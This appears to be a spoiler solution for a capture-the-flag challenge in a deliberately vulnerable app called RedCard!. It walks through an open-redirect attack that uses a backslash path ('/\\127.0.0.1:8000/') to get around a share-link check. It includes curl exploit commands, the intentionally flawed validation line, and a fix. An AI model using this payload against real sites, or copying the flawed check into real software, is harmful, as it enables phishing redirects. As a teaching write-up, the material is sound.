# Long ball over the top (`open-redirect-share-link`) — SPOILER

> [!WARNING]
> Spoiler: this is the full solution. Try the in-app hints first.

**Difficulty:** 2★ · **Category:** broken-access-control · **OWASP:** A01:2025 · **CWE:** CWE-601 (URL Redirection to Untrusted Site)

## Goal

Create a share link (`/s/<code>`) that sends the person who opens it to a different origin.

## Walkthrough

The API is at `http://127.0.0.1:3000` (the full stack; under `npm run dev` use `:5173`, which proxies both `/api` and `/s/`). Nothing needs to leave your machine: a second local web server on another port is a different origin.

1. Start a stand-in for the attacker's site in an empty folder:

   ```bash
   mkdir -p /tmp/other-site && cd /tmp/other-site
   echo '<h1>You left RedCard!</h1>' > index.html
   python3 -m http.server 8000 --bind 127.0.0.1
   ```

2. Log in and look at what the **Share** button sends: `POST /api/share` with `{"path":"/players/7"}`. The client chooses the path. The obvious values are refused with `INVALID_SHARE_PATH`:

   ```bash
   TOKEN=$(curl -s http://127.0.0.1:3000/api/auth/login \
     -H 'Content-Type: application/json' \
     -d '{"username":"paula_cabrera22","password":"iloveyou"}' | jq -r .token)

   for p in 'http://127.0.0.1:8000/' '//127.0.0.1:8000/'; do
     curl -s http://127.0.0.1:3000/api/share -H "Authorization: Bearer $TOKEN" \
       -H 'Content-Type: application/json' -d "{\"path\":\"$p\"}"; echo
   done
   ```

3. Replace the second slash with a backslash. In JSON a backslash is written `\\`:

   ```bash
   CODE=$(curl -s http://127.0.0.1:3000/api/share -H "Authorization: Bearer $TOKEN" \
     -H 'Content-Type: application/json' \
     -d '{"path":"/\\127.0.0.1:8000/"}' | jq -r .code)
   echo "http://127.0.0.1:3000/s/$CODE"
   ```

4. Open that link in a browser. It starts on RedCard! and ends on `http://127.0.0.1:8000/`. The response behind it:

   ```text
   HTTP/1.1 302 Found
   Location: /\127.0.0.1:8000
   ```

   The challenge is solved when the link is **opened** with a `GET`, not when it is created. `curl -i` is enough to trigger it, but use a browser to see the jump: other clients may not treat the backslash as a slash.

## Why it works

The check is in `normalizeSharePath` (`apps/api/src/lib/share-path.ts`), used when a link is created and again in `GET /s/:code` (`apps/api/src/routes/share.ts`):

```ts
// VULN(open-redirect-share-link)
if (input[0] !== '/' || input[1] === '/') return null;
```

The developer knew that `//host` is a scheme-relative URL and blocked it. But for `http` and `https` URLs, the WHATWG URL standard tells browsers to treat `\` like `/`. So `/\127.0.0.1:8000/` is `//127.0.0.1:8000/` to a browser, while to this check it is an ordinary path. Express sends the backslash unchanged in the `Location` header.

Checking twice doesn't help, because both places use the same incomplete rule.

The impact is trust: the victim sees a link to a site they know and lands on one the attacker controls, for example a copy of the login page. In other applications an open redirect can also leak OAuth codes or get around an SSRF allow-list.

## How to fix it

Don't list bad prefixes. Resolve the value the way a browser does and compare origins:

```ts
const base = 'http://redcard.invalid';
if (!URL.canParse(input, base)) return null;
const url = new URL(input, base);
if (url.origin !== base) return null;
return url.pathname + url.search; // store what was parsed, never the raw input
```

Check the result too: a parsed pathname can itself start with `//` (for example from `/.//host`), so reject that.

Better still, when the set of destinations is known, accept only those: match the path against an allow-list of the app's own routes (`/players/:id`, `/clubs/:id`, …) and rebuild it from the parsed parts. Or store a page type and an id instead of a path.

General guidance:

- Validate with the same parser that will consume the value. Differences between two parsers are where these bugs live.
- If you must send users to other sites, show a page that names the destination first.

## References

- OWASP Top 10:2025 — A01 Broken Access Control: <https://owasp.org/Top10/2025/>
- CWE-601: URL Redirection to Untrusted Site: <https://cwe.mitre.org/data/definitions/601.html>
- WHATWG URL Standard, URL parsing: <https://url.spec.whatwg.org/#url-parsing>
- OWASP Unvalidated Redirects and Forwards Cheat Sheet: <https://cheatsheetseries.owasp.org/cheatsheets/Unvalidated_Redirects_and_Forwards_Cheat_Sheet.html>
